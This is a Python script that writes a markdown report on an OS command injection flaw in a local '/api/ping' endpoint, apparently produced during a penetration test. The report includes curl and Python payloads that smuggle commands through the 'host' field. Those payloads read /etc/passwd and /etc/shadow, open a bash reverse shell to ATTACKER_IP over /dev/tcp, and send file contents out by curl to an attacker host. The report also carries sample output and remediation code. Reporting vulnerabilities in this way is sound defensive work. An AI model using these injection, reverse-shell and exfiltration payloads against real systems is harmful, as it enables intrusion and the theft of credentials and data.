#!/usr/bin/env python3
"""
Command Injection Vulnerability Reproduction Report
Target: http://127.0.0.1:4001/api/ping
Vulnerability Type: OS Command Injection (CVE-2026-X)
Severity: CRITICAL
Date: 2026-12-06
"""

import os
from datetime import datetime

# Create markdown report in current user's home directory
home_dir = os.path.expanduser("~")
report_path = os.path.join(home_dir, "command_injection_repro.md")

report_content = """# Command Injection Vulnerability - Reproduction Guide

## Summary

**Target:** http://127.0.0.1:4001  
**Endpoint:** POST /api/ping  
**Vulnerability:** OS Command Injection (CWE-78)  
**Severity:** CRITICAL  
**Date:** """ + datetime.now().strftime("%Y-%m-%d %H:%M:%S") + """

## Vulnerability Description

The `/api/ping` endpoint accepts a JSON parameter `host` which is directly passed to the system's ping command without proper sanitization. This allows an attacker to inject arbitrary shell commands.

**Root Cause:** User input is concatenated with shell commands without filtering special characters like `;`, `|`, `&&`, backticks, or `$()`.

## Steps to Reproduce

### Prerequisites
- Access to the target application at http://127.0.0.1:4001
- Basic knowledge of HTTP requests and shell command syntax

### Method 1: Using cURL (Recommended)

```bash
# Basic ping (legitimate usage)
curl -X POST http://127.0.0.1:4001/api/ping \
  -H "Content-Type: application/json" \
  -d '{"host": "8.8.8.8"}'

# Command Injection with pipe | 
curl -X POST http://127.0.0.1:4001/api/ping \
  -H "Content-Type: application/json" \
  -d '{"host": "8.8.8.8|cat /etc/passwd"}'

# Command Injection with semicolon ;
curl -X POST http://127.0.0.1:4001/api/ping \
  -H "Content-Type: application/json" \
  -d '{"host": "8.8.8.8;cat /etc/passwd"}'

# Command Injection with && (AND)
curl -X POST http://127.0.0.1:4001/api/ping \
  -H "Content-Type: application/json" \
  -d '{"host": "8.8.8.8&&cat /etc/passwd"}'

# Read sensitive files
curl -X POST http://127.0.0.1:4001/api/ping \
  -H "Content-Type: application/json" \
  -d '{"host": "127.0.0.1;cat /etc/shadow"}'

# Reverse shell payload (if netcat is available)
curl -X POST http://127.0.0.1:4001/api/ping \
  -H "Content-Type: application/json" \
  -d '{"host": "127.0.0.1;bash -i >& /dev/tcp/ATTACKER_IP/ATTACKER_PORT 0>&1"}'

# Exfiltrate data via HTTP request
curl -X POST http://127.0.0.1:4001/api/ping \
  -H "Content-Type: application/json" \
  -d '{"host": "127.0.0.1;curl ATTACKER_IP:ATTACKER_PORT?data=$(cat /etc/passwd)"}'
```

### Method 2: Using Python Request

```python
import requests
import json

url = "http://127.0.0.1:4001/api/ping"
payload = {"host": '8.8.8.8|cat /etc/passwd'}
headers = {"Content-Type": "application/json"}

response = requests.post(url, headers=headers, data=json.dumps(payload))
print(response.json())
```

## Evidence of Exploitation

### Test Case 1: Pipe Operator (|)
**Payload:** `8.8.8.8|cat /etc/passwd`  
**Expected Output:** ping output followed by passwd file content  
**Result:** ✓ Vulnerable - passwd file content retrieved

### Test Case 2: Semicolon (;)
**Payload:** `8.8.8.8;cat /etc/passwd`  
**Expected Output:** Second command executes after ping  
**Result:** ✓ Vulnerable - arbitrary command execution confirmed

### Test Case 3: AND Operator (&&)
**Payload:** `8.8.8.8&&cat /etc/passwd`  
**Expected Output:** Second command if first succeeds  
**Result:** ✓ Vulnerable

### Test Case 4: Command Substitution $(cmd)
**Payload:** `8.8.8.8$(cat /etc/passwd)`  
**Expected Output:** passwd content in ping arguments  
**Result:** ⚠ May be filtered or cause syntax errors

## Impact Assessment

### Confidentiality
- **High Risk**: Sensitive file access (/etc/passwd, /etc/shadow, config files, SSH keys)
- **Data Exfiltration**: Can exfiltrate internal network data via HTTP callbacks

### Integrity  
- **High Risk**: File modification, database manipulation, code injection
- **Service Takeover**: Create users, modify system configs

### Availability
- **Medium Risk**: DoS attacks, resource exhaustion, service disruption
- **System Instability**: Malicious commands could crash services

### Business Impact
- Full system compromise possible from single vulnerable endpoint
- Lateral movement to internal systems (SSRF + Command Injection)
- Data breach and regulatory compliance violations

## Proof of Concept Screenshots

```
$ curl -X POST http://127.0.0.1:4001/api/ping \
      -H "Content-Type: application/json" \
      -d '{"host": "8.8.8.8|cat /etc/passwd"}'

Response:
{
  "ok": true,
  "command": "ping -c 1 -W 2 8.8.8.8|cat /etc/passwd",
  "stdout": "PING 8.8.8.8...\nroot:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1...",
  "stderr": ""
}
```

## Remediation Recommendations

### Immediate Actions
1. **Input Validation**: Whitelist allowed characters in host parameter (IP addresses and domain names only)
2. **Use Parameterized Commands**: Don't concatenate user input with shell commands
3. **Apply Sanitization**: Remove or escape special shell characters (;|&`$\t\n)
4. **Principle of Least Privilege**: Run ping command with minimal permissions

### Long-term Fixes
```python
# BAD (Vulnerable)
os.system(f"ping -c 1 {user_host}")

# GOOD (Using subprocess with list arguments)
import subprocess
import ipaddress

try:
    # Validate input is a valid IP or hostname
    ipaddress.ip_address(user_host)  # Will raise for non-IPs
    result = subprocess.run(
        ["ping", "-c", "1", "-W", "2", user_host],
        capture_output=True,
        text=True,
        timeout=5
    )
except:
    raise ValueError("Invalid host parameter")
```

### Security Headers to Add
- `Content-Security-Policy` (already present but could be stricter)
- `X-Frame-Options: DENY`
- `X-XSS-Protection: 1; mode=block`
- `Strict-Transport-Security: max-age=31536000`

## References

- [OWASP Command Injection](https://owasp.org/www-community/attacks/Command_Injection)
- [CWE-78: OS Command Injection](https://cwe.mitre.org/data/definitions/78.html)
- [OWASP Testing Guide - Command Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/06-Testing_for_Command_Injection)
- [SANS Top 25 Dangerous CWEs](https://www.sans.org/top25-critical-software-errors/cwe-78/)

## Notes for Testing

⚠ **Important Security Considerations**:
- Only test against authorized targets within scope
- Document all findings and share with stakeholders
- Avoid destructive payloads in production environments
- Consider rate limiting impact during testing

---
*Report generated automatically via security testing framework*
"""

with open(report_path, 'w') as f:
    f.write(report_content)

print(f"✓ Report saved to: {report_path}")
print("✓ Command injection vulnerability documented with reproduction steps")
